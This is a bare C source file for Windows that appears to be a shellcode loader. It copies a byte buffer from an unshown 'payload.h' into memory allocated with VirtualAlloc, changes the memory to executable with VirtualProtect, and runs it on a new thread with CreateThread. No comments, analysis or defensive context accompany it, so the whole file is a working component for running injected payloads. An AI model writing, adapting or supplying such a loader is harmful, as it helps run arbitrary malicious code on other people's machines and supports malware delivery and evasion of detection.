#include <windows.h>
#include <stdio.h>
#include <string.h>
#include "payload.h"

int main(void) {
    void *mem = VirtualAlloc(NULL, sizeof(buf), MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
    if (!mem) { printf("VirtualAlloc failed\n"); return 1; }

    memcpy(mem, buf, sizeof(buf));

    DWORD oldProtect;
    VirtualProtect(mem, sizeof(buf), PAGE_EXECUTE_READ, &oldProtect);

    HANDLE hThread = CreateThread(NULL, 0, (LPTHREAD_START_ROUTINE)mem, NULL, 0, NULL);
    if (!hThread) { printf("CreateThread failed\n"); return 1; }

    WaitForSingleObject(hThread, INFINITE);
    return 0;
}
